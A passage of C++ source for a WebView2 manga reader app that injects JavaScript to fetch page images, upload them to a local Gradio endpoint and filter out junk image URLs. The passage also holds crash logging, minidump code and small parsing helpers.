L"catch(e){}}}"
L"}catch(e){}";

static const wchar_t *MT_GETFIELD_JS =
L"(function(){try{"
L"var el=document.querySelector('#manga_inp_path textarea')"
L"||document.querySelector('[id*=\"manga_inp_path\"] textarea')"
L"||document.querySelector('#manga_inp_path input');"
L"var v=el?String(el.value||''):'';"
L"var p=v.split(/\\n|,/).map(function(x){return x.trim()})"
L".filter(function(x){return x.length>0});"
    L"if(!p.length||p.length>1)return '';"
    L"var t=p[0];"
    L"if(/^(?:[A-Za-z]:[\\\\/]|\\/)/.test(t))return '__MT_MANY__';"
    L"if(/\\.(jpe?g|png|webp|gif|avif|bmp)([?#]|$)/i.test(t))"
    L"return '__MT_MANY__';"
    L"return t;"
L"}catch(e){return ''}})()";

static std::wstring g_logNear;
static std::wstring g_logMain;
static std::wstring g_dirNear;
static std::wstring g_dirMain;

static const wchar_t MT_READER_WATCH_JS[] =
    L"(function(){try{if(document.getElementById('mangaReaderOverlay'))return 'R';"
    L"var m=document.getElementById('mt_source_mount');"
    L"if(m&&(m.classList.contains('mt-open')||(m.shadowRoot&&m.shadowRoot.querySelector('dialog[open]'))))return 'H';"
    L"if(document.getElementById('mtWbrOv'))return 'H';return '0'}catch(e){return '0'}})()";

static const wchar_t MT_READER_REFRESH_JS[] =
    L"(function(){try{var o=document.getElementById('mangaReaderOverlay');"
    L"if(!o)return '0';var f=o.querySelector('iframe');if(!f)return '0';"
    L"try{if(f.contentWindow&&f.contentWindow.location)"
    L"f.contentWindow.location.reload();return '1'}"
    L"catch(e){f.src=f.src;return '1'}}catch(e){return '0'}})()";

static std::wstring MtDlOneJs(int idx, int slot, const std::wstring &quotedUrl) {
    wchar_t ib[64];
    swprintf(ib, 64, L"var IDX=%d,SLOT=%d;", idx, slot);
    return std::wstring(L"(function(){") + std::wstring(ib)
        + L"function sendBack(d){try{"
          L"d=String(d||'');"
          L"var wv=window.__mtWv2||(window.chrome&&window.chrome.webview);"
          L"if(!wv||!wv.postMessage)return;"
          L"var CH=262144;"
          L"if(d.length<=CH){wv.postMessage('MTDL '+IDX+' '+SLOT+' '+d);return}"
          L"var n=Math.ceil(d.length/CH);"
          L"for(var c=0;c<n;c++){wv.postMessage('MTDLC '+IDX+' '+SLOT+' '+c+' '+n+' '+d.slice(c*CH,(c+1)*CH))}"
          L"}catch(e){}}"
          L"try{var u=" + quotedUrl + L";if(!u){sendBack('');return 0}"
          L"function cwin(){try{if(window.__mtCleanW&&window.__mtCleanW.HTMLCanvasElement)return window.__mtCleanW}catch(e){}try{var p=document.head||document.documentElement||document.body;if(!p)return null;var f=document.createElement('iframe');f.style.cssText='position:fixed;left:-9999px;top:-9999px;width:1px;height:1px;opacity:0;pointer-events:none';p.appendChild(f);if(f.contentWindow&&f.contentWindow.HTMLCanvasElement){window.__mtCleanW=f.contentWindow;return window.__mtCleanW}f.remove()}catch(e){}return null}"
          L"function cdraw(ctx){var a=Array.prototype.slice.call(arguments,1);try{if(window.__mtNat&&window.__mtNat.di)return window.__mtNat.di.apply(ctx,a)}catch(e){}try{var cw=cwin();if(cw&&cw.CanvasRenderingContext2D)return cw.CanvasRenderingContext2D.prototype.drawImage.apply(ctx,a)}catch(e){}return ctx.drawImage.apply(ctx,a)}"
          L"function ctodata(cv){try{if(window.__mtNat&&window.__mtNat.td){var d0=window.__mtNat.td.call(cv,'image/jpeg',0.92);if(d0&&String(d0).indexOf('data:image/')===0)return d0}}catch(e){}try{var cw=cwin();if(cw&&cw.HTMLCanvasElement){var d1=cw.HTMLCanvasElement.prototype.toDataURL.call(cv,'image/jpeg',0.92);if(d1&&String(d1).indexOf('data:image/')===0)return d1}}catch(e){}try{var d2=cv.toDataURL('image/jpeg',0.92);return(d2&&String(d2).indexOf('data:image/')===0)?d2:''}catch(e){}return ''}"
          L"function ctoblob(cv,cb){try{if(window.__mtNat&&window.__mtNat.tb){window.__mtNat.tb.call(cv,function(b){if(b&&b.size){cb(b);return}try{var cw0=cwin();if(cw0&&cw0.HTMLCanvasElement){cw0.HTMLCanvasElement.prototype.toBlob.call(cv,cb,'image/jpeg',0.92);return}}catch(e2){}cb(null)},'image/jpeg',0.92);return}}catch(e){}try{var cw=cwin();if(cw&&cw.HTMLCanvasElement){cw.HTMLCanvasElement.prototype.toBlob.call(cv,cb,'image/jpeg',0.92);return}}catch(e){}if(cv.toBlob)cv.toBlob(cb,'image/jpeg',0.92);else cb(null)}"
          L"function afix(b){return (window.__mtFixBlob?window.__mtFixBlob(b):Promise.resolve(b)).then(function(fb){b=fb||b;"
          L"return new Promise(function(res){try{"
          L"var bt=String((b&&b.type)||'').toLowerCase();"
          L"if(!b||(bt.indexOf('avif')<0&&bt.indexOf('heic')<0&&bt.indexOf('jp2')<0)){res(b);return}"
          L"createImageBitmap(b).then(function(bp){try{"
          L"var c=document.createElement('canvas');c.width=bp.width||1;c.height=bp.height||1;"
          L"var ctx=c.getContext('2d');cdraw(ctx,bp,0,0);"
          L"ctoblob(c,function(j){res(j||b)})"
          L"}catch(e){res(b)}}).catch(function(){res(b)})"
          L"}catch(e){res(b)}})})}"
          L"function toDu(b){if(!b)return Promise.resolve('');return afix(b).then(function(nb){"
          L"return new Promise(function(res){try{var f=new FileReader();"
          L"f.onload=function(){res(String(f.result||''))};f.onerror=function(){res('')};f.readAsDataURL(nb)}"
          L"catch(e){res('')}})})}"
          L"var k=String(u).split('#')[0];"
          L"var p0=(window.__MT_BLOBS&&window.__MT_BLOBS[k]&&window.__MT_BLOBS[k].size)?toDu(window.__MT_BLOBS[k]):Promise.resolve('');"
          L"p0.then(function(d0){"
          L"if(d0&&d0.indexOf('data:image')===0)return d0;"
          L"function fgo(o){return fetch(u,o).then(function(r){if(!r.ok)return null;return r.blob()}).catch(function(){return null})}"
          L"return fgo().then(function(b){if(b)return b;return fgo({credentials:'include'})})"
          L".then(function(b){return b?toDu(b):''})"
          L"}).then(function(d){if(d&&d.indexOf('data:image')===0)return d;"
          L"if(String(u).indexOf('blob:')!==0)return '';"
          L"return new Promise(function(res2){try{var im=null;"
          L"try{var cs=document.querySelectorAll('img');for(var q=0;q<cs.length;q++){var ss='';try{ss=cs[q].currentSrc||cs[q].src||''}catch(e5){}if(ss&&ss.split('#')[0]===k){im=cs[q];break}}}catch(e7){}"
          L"if(im&&im.complete&&im.naturalWidth>0){try{var cv2=document.createElement('canvas');cv2.width=im.naturalWidth;cv2.height=im.naturalHeight;cdraw(cv2.getContext('2d'),im,0,0);var du2=ctodata(cv2);if(du2){res2(du2);return}}catch(e6){}}"
          L"im=new Image();im.onload=function(){try{var cv=document.createElement('canvas');cv.width=im.naturalWidth||1;cv.height=im.naturalHeight||1;cdraw(cv.getContext('2d'),im,0,0);res2(ctodata(cv)||'')}catch(e){res2('')}};"
          L"im.onerror=function(){res2('')};im.src=u}catch(e){res2('')}})"
          L"}).then(function(d){sendBack(d&&d.indexOf('data:image')===0?d:'')})"
          L".catch(function(){sendBack('')});return 1}catch(e){sendBack('');return 0}})()";
}

static std::wstring MtUpOneJs(int idx, const std::wstring &quotedDataUrl) {
    wchar_t ib[32];
    swprintf(ib, 32, L"%d", idx);
    return std::wstring(
        L"(function(){try{"
        L"window.__mtUp=window.__mtUp||{ok:0,paths:[]};"
        L"var i=") + std::wstring(ib)
        + L";var d=" + quotedDataUrl + L";"
          L"var cm=d.indexOf(',');"
          L"if(cm<0)throw 0;"
          L"var hd=d.slice(0,cm);"
          L"var mm=hd.match(/^data:([^;]+)/i);"
          L"var mt=(mm&&mm[1])?mm[1]:'image/jpeg';"
          L"var ex=mt.split('/')[1]||'jpg';if(ex==='jpeg')ex='jpg';"
          L"if(!/^[a-z0-9]{2,5}$/.test(ex))ex='jpg';"
          L"var bin=atob(d.slice(cm+1)),u8=new Uint8Array(bin.length);"
          L"for(var j=0;j<bin.length;j++)u8[j]=bin.charCodeAt(j);"
          L"var b=new Blob([u8],{type:mt});"
          L"var fd=new FormData();"
          L"fd.append('files',b,'page_'+(i+1)+'.'+ex);"
          L"fetch('gradio_api/upload',{method:'POST',body:fd})"
          L".then(function(r){if(r.status===404)return fetch('upload',{method:'POST',body:fd});return r})"
          L".then(function(r){return r.ok?r.json():[]})"
          L".then(function(a){if(a&&a[0])window.__mtUp.paths[i]=String(a[0])})"
          L".catch(function(){})"
          L".then(function(){window.__mtUp.ok++;"
          L"try{if(window.chrome&&window.chrome.webview)window.chrome.webview.postMessage('MTUP '+window.__mtUp.ok)}catch(e){}});"
          L"return 1}catch(e){"
          L"try{window.__mtUp=window.__mtUp||{ok:0,paths:[]};window.__mtUp.ok++;"
          L"if(window.chrome&&window.chrome.webview)window.chrome.webview.postMessage('MTUP '+window.__mtUp.ok)}catch(e2){}"
          L"return 0}})()";
}

static std::wstring MtUpPollJs(int total) {
    wchar_t tb[32];
    swprintf(tb, 32, L"%d", total);
    return std::wstring(
        L"(function(){try{"
        L"var u=window.__mtUp||{ok:0};"
        L"var t=") + std::wstring(tb) + L";"
        L"return String(u.ok||0)+'/'+String(t||1)"
        L"}catch(e){return '0/1'}})()";
}

static const wchar_t MT_UP_FILL_JS[] =
    L"(function(){try{"
    L"var u=window.__mtUp;if(!u)return 0;"
    L"var p=(u.paths||[]).filter(Boolean);"
    L"if(!p.length)return 0;"
    L"if(window.__mtFillLinks){"
    L"window.__mtFillLinks(p.join('\\n'));"
    L"alert('__MT_FILLED__'+p.length+'__MT_FILLED2__')}"
    L"return 1}catch(e){return 0}})()";

static void MtWriteLog(const std::wstring &path, const char *line) {
    if (path.empty() || line == NULL)
        return;
    FILE *f = _wfopen(path.c_str(), L"a");
    if (f == NULL)
        return;
    SYSTEMTIME st;
    GetLocalTime(&st);
    fprintf(f, "%04u-%02u-%02u %02u:%02u:%02u %s\n",
            (unsigned)st.wYear, (unsigned)st.wMonth, (unsigned)st.wDay,
            (unsigned)st.wHour, (unsigned)st.wMinute, (unsigned)st.wSecond,
            line);
    fclose(f);
}

static void MtLog(const char *line) {
    MtWriteLog(g_logNear, line);
    MtWriteLog(g_logMain, line);
}

static void MtLogHr(const char *what, HRESULT hr) {
    char b[120];
    sprintf(b, "%s hr=%08lX", what, (unsigned long)hr);
    MtLog(b);
}

static void MtInitLogPath(void) {
    WCHAR base[MAX_PATH];
    WCHAR exe[MAX_PATH];
    DWORD n = GetModuleFileNameW(NULL, exe, MAX_PATH);
    if (n > 0 && n < MAX_PATH) {
        std::wstring dir(exe);
        size_t cut = dir.find_last_of(L"\\/");
        if (cut != std::wstring::npos) {
            g_dirNear = dir.substr(0, cut);
            g_logNear = g_dirNear + L"\\run.log";
        }
    }
    if (GetEnvironmentVariableW(L"LOCALAPPDATA", base, MAX_PATH) > 0) {
        g_dirMain = std::wstring(base) + L"\\MangaCloud";
        CreateDirectoryW(g_dirMain.c_str(), NULL);
        g_logMain = g_dirMain + L"\\run.log";
    }
}

static void MtDarkTitleBar(HWND hwnd) {
    if (hwnd == NULL)
        return;
    HMODULE dwm = LoadLibraryW(L"dwmapi.dll");
    if (dwm == NULL)
        return;
    typedef HRESULT (WINAPI *MtDwmSetFn)(HWND, DWORD, const void *, DWORD);
    MtDwmSetFn set = (MtDwmSetFn)(void *)(uintptr_t)GetProcAddress(
        dwm, "DwmSetWindowAttribute");
    if (set == NULL)
        return;
    BOOL dark = TRUE;
    if (FAILED(set(hwnd, 20, &dark, sizeof(dark))))
        set(hwnd, 19, &dark, sizeof(dark));
}

typedef BOOL (WINAPI *MtMiniDumpFn)(HANDLE, DWORD, HANDLE, DWORD,
                                    const void *, const void *, const void *);
typedef struct MtMiniDumpExcInfo {
    DWORD ThreadId;
    EXCEPTION_POINTERS *ExceptionPointers;
    BOOL ClientPointers;
} MtMiniDumpExcInfo;

static BOOL g_inCrash = FALSE;

static int g_dumpCount = 0;

static void MtWriteMinidump(EXCEPTION_POINTERS *ep) {
    if (g_dumpCount >= 8)
        return;
    HMODULE db = LoadLibraryW(L"dbghelp.dll");
    if (db == NULL)
        return;
    g_dumpCount++;
    MtMiniDumpFn fn = (MtMiniDumpFn)(void *)(uintptr_t)GetProcAddress(
        db, "MiniDumpWriteDump");
    if (fn == NULL)
        return;
    const wchar_t *names[2] = {NULL, NULL};
    std::wstring nearDump, mainDump;
    if (!g_dirNear.empty()) {
        nearDump = g_dirNear + L"\\MangaCloud-crash.dmp";
        names[0] = nearDump.c_str();
    }
    if (!g_dirMain.empty()) {
        mainDump = g_dirMain + L"\\MangaCloud-crash.dmp";
        names[1] = mainDump.c_str();
    }
    for (int i = 0; i < 2; i++) {
        if (names[i] == NULL)
            continue;
        HANDLE h = CreateFileW(names[i], GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h == INVALID_HANDLE_VALUE)
            continue;
        MtMiniDumpExcInfo mei;
        mei.ThreadId = GetCurrentThreadId();
        mei.ExceptionPointers = ep;
        mei.ClientPointers = FALSE;
        fn(GetCurrentProcess(), GetCurrentProcessId(), h,
           0  , &mei, NULL, NULL);
        CloseHandle(h);
    }
}

static LONG WINAPI MtCrashFilter(EXCEPTION_POINTERS *ep) {
    if (g_inCrash)
        return EXCEPTION_CONTINUE_SEARCH;
    g_inCrash = TRUE;
    char b[256];
    unsigned long code = 0;
    void *addr = NULL;
    ULONG_PTR rw = 99, target = 0;
    if (ep != NULL && ep->ExceptionRecord != NULL) {
        code = (unsigned long)ep->ExceptionRecord->ExceptionCode;
        addr = ep->ExceptionRecord->ExceptionAddress;
        if (ep->ExceptionRecord->ExceptionInformation != NULL
                && ep->ExceptionRecord->NumberParameters >= 2) {
            rw = (ULONG_PTR)ep->ExceptionRecord->ExceptionInformation[0];
            target = (ULONG_PTR)ep->ExceptionRecord->ExceptionInformation[1];
        }
    }
    HMODULE img = GetModuleHandleW(NULL);
    sprintf(b, "CRASH code=%08lX addr=%p imgbase=%p type=%lu target=0x%llX",
            code, addr, (void *)img, (unsigned long)rw,
            (unsigned long long)target);
    MtLog(b);
    if (addr != NULL && img != NULL) {
        char b2[96];
        sprintf(b2, "CRASH offset=+%llX",
                (unsigned long long)((uintptr_t)addr - (uintptr_t)img));
        MtLog(b2);
    }
    {
        void *fr[24];
        USHORT n = CaptureStackBackTrace(0, 24, fr, NULL);
        for (USHORT i = 0; i < n; i++) {
            char b3[96];
            if (img != NULL
                    && (uintptr_t)fr[i] >= (uintptr_t)img
                    && (uintptr_t)fr[i] < (uintptr_t)img + 0x4000000u) {
                sprintf(b3, "stack[%u] +0x%llX", (unsigned)i,
                        (unsigned long long)((uintptr_t)fr[i]
                                             - (uintptr_t)img));
            } else {
                sprintf(b3, "stack[%u] %p", (unsigned)i, fr[i]);
            }
            MtLog(b3);
        }
    }
    MtWriteMinidump(ep);
    return EXCEPTION_CONTINUE_SEARCH;
}

typedef BOOL (WINAPI *MtSymInitFn)(HANDLE, PCSTR, BOOL);
typedef BOOL (WINAPI *MtSymFromAddrFn)(HANDLE, DWORD64, DWORD64 *, void *);
static MtSymInitFn g_symInit = NULL;
static MtSymFromAddrFn g_symFromAddr = NULL;
static BOOL g_symTried = FALSE;

static void MtSymName(void *addr, char *out, size_t outsz) {
    if (out == NULL || outsz == 0)
        return;
    out[0] = 0;
    if (!g_symTried) {
        g_symTried = TRUE;
        HMODULE db = LoadLibraryW(L"dbghelp.dll");
        if (db != NULL) {
            g_symInit = (MtSymInitFn)(void *)(uintptr_t)GetProcAddress(
                db, "SymInitialize");
            g_symFromAddr = (MtSymFromAddrFn)(void *)(uintptr_t)
                GetProcAddress(db, "SymFromAddr");
        }
        if (g_symInit != NULL)
            g_symInit(GetCurrentProcess(), NULL, TRUE);
    }
    if (g_symFromAddr == NULL)
        return;
    struct { ULONG SizeOfStruct; ULONG TypeIndex; ULONG64 Reserved[2];
             ULONG Index; ULONG Size; ULONG64 ModBase; ULONG Flags;
             ULONG64 Value; ULONG64 Address; ULONG Register;
             ULONG Scope; ULONG Tag; ULONG NameLen; ULONG MaxNameLen;
             char Name[128]; } si;
    si.SizeOfStruct = 88;
    si.MaxNameLen = 128;
    DWORD64 disp = 0;
    if (g_symFromAddr(GetCurrentProcess(), (DWORD64)(uintptr_t)addr,
                      &disp, &si)) {
        _snprintf(out, outsz - 1, "%s+0x%llX",
                  si.Name, (unsigned long long)disp);
        out[outsz - 1] = 0;
    }
}

static int MtSehLog(const char *who, EXCEPTION_POINTERS *ep) {
    char b[200];
    unsigned long code = 0;
    void *addr = NULL;
    unsigned long rw = 99;
    unsigned long long target = 0;
    if (ep != NULL && ep->ExceptionRecord != NULL) {
        code = (unsigned long)ep->ExceptionRecord->ExceptionCode;
        addr = ep->ExceptionRecord->ExceptionAddress;
        if (ep->ExceptionRecord->ExceptionInformation != NULL
                && ep->ExceptionRecord->NumberParameters >= 2) {
            rw = (unsigned long)ep->ExceptionRecord->ExceptionInformation[0];
            target = (unsigned long long)
                ep->ExceptionRecord->ExceptionInformation[1];
        }
    }
    char sym[160];
    MtSymName(addr, sym, sizeof(sym));
    sprintf(b, "SEH-CAUGHT %s code=%08lX addr=%p type=%lu target=0x%llX%s%s",
            who, code, addr, rw, target,
            sym[0] ? " sym=" : "", sym);
    MtLog(b);
    {
        char bg[160];
        sprintf(bg,
                "SEH-STATE webApp=%p appCtl=%p webBr=%p brCtl=%p "
                "hwnd=%p hwndBr=%p brPending=%d",
                (void *)g_webApp, (void *)g_appCtl, (void *)g_webBr,
                (void *)g_brCtl, (void *)g_hwnd, (void *)g_hwndBr,
                (int)g_brPending);
        MtLog(bg);
    }
    {
        HMODULE img = GetModuleHandleW(NULL);
        if (addr != NULL && img != NULL) {
            char b2[96];
            sprintf(b2, "SEH offset=+%llX",
                    (unsigned long long)((uintptr_t)addr - (uintptr_t)img));
            MtLog(b2);
        }
        void *fr[24];
        USHORT n = CaptureStackBackTrace(0, 24, fr, NULL);
        for (USHORT i = 0; i < n; i++) {
            char b3[96];
            if (img != NULL
                    && (uintptr_t)fr[i] >= (uintptr_t)img
                    && (uintptr_t)fr[i] < (uintptr_t)img + 0x4000000u) {
                sprintf(b3, "seh-stack[%u] +0x%llX", (unsigned)i,
                        (unsigned long long)((uintptr_t)fr[i]
                                             - (uintptr_t)img));
            } else {
                sprintf(b3, "seh-stack[%u] %p", (unsigned)i, fr[i]);
            }
            MtLog(b3);
        }
    }
    MtWriteMinidump(ep);
    return EXCEPTION_EXECUTE_HANDLER;
}

static void MtUnescape(const wchar_t *src, size_t len, std::wstring &out) {
    for (size_t i = 0; i < len; i++) {
        wchar_t c = src[i];
        if (c == L'\\' && i + 1 < len) {
            wchar_t e = src[++i];
            if (e == L'"') out += L'"';
            else if (e == L'\\') out += L'\\';
            else if (e == L'/') out += L'/';
            else if (e == L'n') out += L'\n';
            else if (e == L'r') out += L'\r';
            else if (e == L't') out += L'\t';
            else if (e == L'b') out += L'\b';
            else if (e == L'f') out += L'\f';
            else if (e == L'u' && i + 4 < len) {
                unsigned v = 0;
                for (int k = 1; k <= 4; k++) {
                    wchar_t h = src[++i];
                    v <<= 4;
                    if (h >= L'0' && h <= L'9') v |= (unsigned)(h - L'0');
                    else if (h >= L'a' && h <= L'f') v |= (unsigned)(h - L'a' + 10);
                    else if (h >= L'A' && h <= L'F') v |= (unsigned)(h - L'A' + 10);
                }
                out += (wchar_t)v;
            } else {
                out += e;
            }
        } else {
            out += c;
        }
    }
}

static bool MtParseStringArray(const wchar_t *s, std::vector<std::wstring> &out) {
    if (s == NULL)
        return false;
    while (*s == L' ' || *s == L'\t' || *s == L'\r' || *s == L'\n')
        s++;
    if (*s != L'[')
        return false;
    s++;
    while (*s == L' ' || *s == L'\t')
        s++;
    if (*s == L']')
        return true;
    for (;;) {
        while (*s == L' ' || *s == L'\t' || *s == L',')
            s++;
        if (*s != L'"')
            return false;
        s++;
        const wchar_t *start = s;
        while (*s && *s != L'"') {
            if (*s == L'\\' && *(s + 1))
                s++;
            s++;
        }
        if (*s != L'"')
            return false;
        std::wstring u;
        MtUnescape(start, (size_t)(s - start), u);
        if (!u.empty())
            out.push_back(u);
        s++;
        while (*s == L' ' || *s == L'\t')
            s++;
        if (*s == L',')
            continue;
        if (*s == L']')
            return true;
        return false;
    }
}

static bool MtParseMaybeWrapped(const wchar_t *s,
                                 std::vector<std::wstring> &out) {
    if (s == NULL)
        return false;
    while (*s == L' ' || *s == L'\t' || *s == L'\r' || *s == L'\n')
        s++;
    if (wcsncmp(s, L"null", 4) == 0)
        return true;
    if (MtParseStringArray(s, out))
        return true;
    if (*s == L'"') {
        s++;
        const wchar_t *start = s;
        while (*s && *s != L'"') {
            if (*s == L'\\' && *(s + 1))
                s++;
            s++;
        }
        if (*s != L'"')
            return false;
        std::wstring inner;
        MtUnescape(start, (size_t)(s - start), inner);
        return MtParseStringArray(inner.c_str(), out);
    }
    return false;
}

static std::wstring MtParseJsonString(const wchar_t *s) {
    std::wstring out;
    if (s == NULL)
        return out;
    while (*s == L' ' || *s == L'\t' || *s == L'\r' || *s == L'\n')
        s++;
    if (wcsncmp(s, L"null", 4) == 0)
        return out;
    if (*s != L'"')
        return out;
    s++;
    const wchar_t *start = s;
    while (*s && *s != L'"') {
        if (*s == L'\\' && *(s + 1))
            s++;
        s++;
    }
    if (*s != L'"')
        return out;
    MtUnescape(start, (size_t)(s - start), out);
    size_t a = out.find_first_not_of(L" \t\r\n");
    if (a == std::wstring::npos)
        return std::wstring();
    size_t b = out.find_last_not_of(L" \t\r\n");
    return out.substr(a, b - a + 1);
}

static std::string MtUrlEncode(const std::wstring &in) {
    std::string out;
    int need = WideCharToMultiByte(CP_UTF8, 0, in.c_str(), (int)in.size(),
                                   NULL, 0, NULL, FALSE);
    if (need <= 0)
        return out;
    std::vector<char> buf((size_t)need + 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, in.c_str(), (int)in.size(),
                        &buf[0], need, NULL, FALSE);
    static const char *hex = "0123456789ABCDEF";
    for (size_t i = 0; i < (size_t)need; i++) {
        unsigned char c = (unsigned char)buf[i];
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
            (c >= '0' && c <= '9') ||
            c == '-' || c == '_' || c == '.' || c == '!' || c == '~' ||
            c == '*' || c == '\'' || c == '(' || c == ')') {
            out += (char)c;
        } else {
            out += '%';
            out += hex[c >> 4];
            out += hex[c & 15];
        }
    }
    return out;
}

static std::wstring MtWideFromAscii(const std::string &s) {
    std::wstring w;
    w.reserve(s.size());
    for (size_t i = 0; i < s.size(); i++)
        w += (wchar_t)(unsigned char)s[i];
    return w;
}

static std::wstring MtJsQuote(const std::wstring &s) {
    std::wstring o = L"\"";
    for (size_t i = 0; i < s.size(); i++) {
        wchar_t c = s[i];
        if (c == L'"') o += L"\\\"";
        else if (c == L'\\') o += L"\\\\";
        else if (c == L'\n') o += L"\\n";
        else if (c == L'\r') o += L"\\r";
        else if (c == L'\t') o += L"\\t";
        else if (c < 0x20) {
            wchar_t b[8];
            swprintf(b, 8, L"\\u%04x", (unsigned)c);
            o += b;
        } else {
            o += c;
        }
    }
    o += L"\"";
    return o;
}

static std::wstring MtSearchOrUrl(const std::wstring &s) {
    if (_wcsnicmp(s.c_str(), L"http://", 7) == 0
            || _wcsnicmp(s.c_str(), L"https://", 8) == 0)
        return s;
    BOOL domain = (s.find(L' ') == std::wstring::npos)
                  && (s.find(L'\t') == std::wstring::npos);
    int dots = 0;
    for (size_t i = 0; domain && i < s.size(); i++) {
        wchar_t c = s[i];
        if (c == L'.') {
            dots++;
        } else if (!((c >= L'a' && c <= L'z') ||
                     (c >= L'A' && c <= L'Z') ||
                     (c >= L'0' && c <= L'9') ||
                     c == L'-' || c == L'_' || c == L':' ||
                     c == L'/' || c == L'?' || c == L'#' ||
                     c == L'~' || c == L'.')) {
            domain = FALSE;
        }
    }
    if (domain && dots > 0)
        return std::wstring(L"https://") + s;
    return std::wstring(L"https://www.google.com/search?q=")
           + MtWideFromAscii(MtUrlEncode(s));
}

// بیلی‌بیلی: با isCalled=true در URL، اسپاِ فصل ریدایرکتِ خودکارِ بازکردنِ اپ
// (bilicomic://...) را انجام نمیدهد و خواندنِ وب ادامه مییابد
static std::wstring MtFixSiteUrl(const std::wstring &u) {
    static const wchar_t *BILI_HTTPS = L"https://manga.bilibili.com/m/";
    static const wchar_t *BILI_HTTP = L"http://manga.bilibili.com/m/";
    BOOL bili = _wcsnicmp(u.c_str(), BILI_HTTPS, wcslen(BILI_HTTPS)) == 0 ||
                _wcsnicmp(u.c_str(), BILI_HTTP, wcslen(BILI_HTTP)) == 0;
    if (bili && u.find(L"isCalled=") == std::wstring::npos) {
        size_t hi = u.find(L'#');
        std::wstring base = (hi == std::wstring::npos) ? u : u.substr(0, hi);
        std::wstring frag = (hi == std::wstring::npos) ? L"" : u.substr(hi);
        return base + ((base.find(L'?') == std::wstring::npos)
                       ? L"?isCalled=true" : L"&isCalled=true") + frag;
    }
    return u;
}

static BOOL MtHasI(const std::wstring &hay, const wchar_t *needle) {
    if (needle == NULL || *needle == 0)
        return TRUE;
    size_t nl = wcslen(needle);
    if (hay.size() < nl)
        return FALSE;
    for (size_t i = 0; i + nl <= hay.size(); i++) {
        size_t k = 0;
        while (k < nl) {
            wchar_t a = hay[i + k];
            wchar_t b = needle[k];
            if (a >= L'A' && a <= L'Z') a = a - L'A' + L'a';
            if (b >= L'A' && b <= L'Z') b = b - L'A' + L'a';
            if (a != b)
                break;
            k++;
        }
        if (k == nl)
            return TRUE;
    }
    return FALSE;
}

static std::wstring MtUrlBase(const std::wstring &u) {
    size_t h = u.find_first_of(L"#?");
    return (h == std::wstring::npos) ? u : u.substr(0, h);
}

static BOOL MtEndsWithI(const std::wstring &b, const wchar_t *ext) {
    size_t el = wcslen(ext);
    if (b.size() < el)
        return FALSE;
    return _wcsicmp(b.c_str() + (b.size() - el), ext) == 0;
}

static BOOL MtDimTag(const std::wstring &b) {
    for (size_t i = 1; i + 6 < b.size(); i++) {
        if (b[i - 1] != L'-' && b[i - 1] != L'_')
            continue;
        size_t p = i;
        int d1 = 0;
        while (p < b.size() && b[p] >= L'0' && b[p] <= L'9' && d1 < 4) {
            p++; d1++;
        }
        if (d1 < 2 || p >= b.size() || b[p] != L'x')
            continue;
        p++;
        int d2 = 0;
        while (p < b.size() && b[p] >= L'0' && b[p] <= L'9' && d2 < 4) {
            p++; d2++;
        }
        if (d2 < 2)
            continue;
        if (p < b.size() && (b[p] == L'.' || b[p] == L'/' || b[p] == L'\\'
                             || b[p] == L'-' || b[p] == L'_'))
            return TRUE;
    }
    return FALSE;
}

static int MtQuerySize(const std::wstring &u) {
    static const wchar_t *names[] = {
        L"type=", L"size=", L"w=", L"h=", L"width=", L"height=", NULL };
    for (int ni = 0; names[ni]; ni++) {
        size_t nl = wcslen(names[ni]) - 1;
        for (size_t i = 0; i + nl < u.size(); i++) {
            if (u[i] != L'?' && u[i] != L'&')
                continue;
            size_t nvStart = i + 1;
            if (_wcsnicmp(u.c_str() + nvStart, names[ni], nl + 1) != 0)
                continue;
            size_t p = nvStart + nl + 1;
            BOOL fFlag = FALSE;
            if (p < u.size() && (u[p] == L'f' || u[p] == L'F')) {
                fFlag = TRUE;
                p++;
            }
            int d1 = 0;
            long v1 = 0;
            while (p < u.size() && u[p] >= L'0' && u[p] <= L'9' && d1 < 4) {
                v1 = v1 * 10 + (u[p] - L'0');
                p++; d1++;
            }
            if (d1 == 0)
                continue;
            long v2 = 0;
            int d2 = 0;
            if (p < u.size() && (u[p] == L'_' || u[p] == L'x'
                                 || u[p] == L'X')) {
                size_t q2 = p + 1;
                while (q2 < u.size() && u[q2] >= L'0' && u[q2] <= L'9'
                       && d2 < 4) {
                    v2 = v2 * 10 + (u[q2] - L'0');
                    q2++; d2++;
                }
            }
            if (d2 > 0)
                return (int)((v1 > v2) ? v1 : v2);
            if (fFlag && d1 > 0)
                return (int)v1;
        }
    }
    return 0;
}

static BOOL MtJunkUrl(const std::wstring &uRaw) {
    if (uRaw.empty())
        return TRUE;
    if (_wcsnicmp(uRaw.c_str(), L"data:", 5) == 0)
        return TRUE;
    if (_wcsnicmp(uRaw.c_str(), L"blob:", 5) == 0)
        return FALSE;
    if (_wcsnicmp(uRaw.c_str(), L"http://", 7) != 0
            && _wcsnicmp(uRaw.c_str(), L"https://", 8) != 0)
        return TRUE;
    std::wstring b = MtUrlBase(uRaw);
    static const wchar_t *badExt[] = {
        L".svg", L".ico", L".gif", L".css", L".js", L".mjs", L".json",
        L".html", L".htm", L".xml", L".txt", L".pdf", L".zip", L".rar",
        L".7z", L".gz", L".mp4", L".webm", L".mp3", L".m4a", L".ogg",
        L".wav", L".woff", L".woff2", L".ttf", L".otf", L".eot", L".map",
        NULL };
    for (int i = 0; badExt[i]; i++)
        if (MtEndsWithI(b, badExt[i]))
            return TRUE;
    if (MtDimTag(b))
        return TRUE;
    if (MtHasI(b, L"login") || MtHasI(b, L"signin")
            || MtHasI(b, L"signup") || MtHasI(b, L"register")
            || MtHasI(b, L"servicelogin") || MtHasI(b, L"oauth"))
        return TRUE;
    int q = MtQuerySize(uRaw);
    if (q > 0 && q <= 400)
        return TRUE;
    static const wchar_t *junkWords[] = {
        L"logo", L"icon", L"avatar", L"banner", L"sprite", L"favicon",
        L"badge", L"flag", L"button", L"emoji", L"thumb", L"thumbnail",
        L"thumbnails", L"placeholder", L"blank", L"spacer", L"transparen",
        L"loading", L"spinner", L"pixel", L"profile", L"rating", L"share",
        L"follow", L"comment", L"credits", NULL };
    for (int i = 0; junkWords[i]; i++)
        if (MtHasI(b, junkWords[i]))
            return TRUE;
    static const wchar_t *junkDirs[] = {
        L"/covers/", L"/cover/", L"/thumbs/", L"/thumb/", L"/thumbnails/",
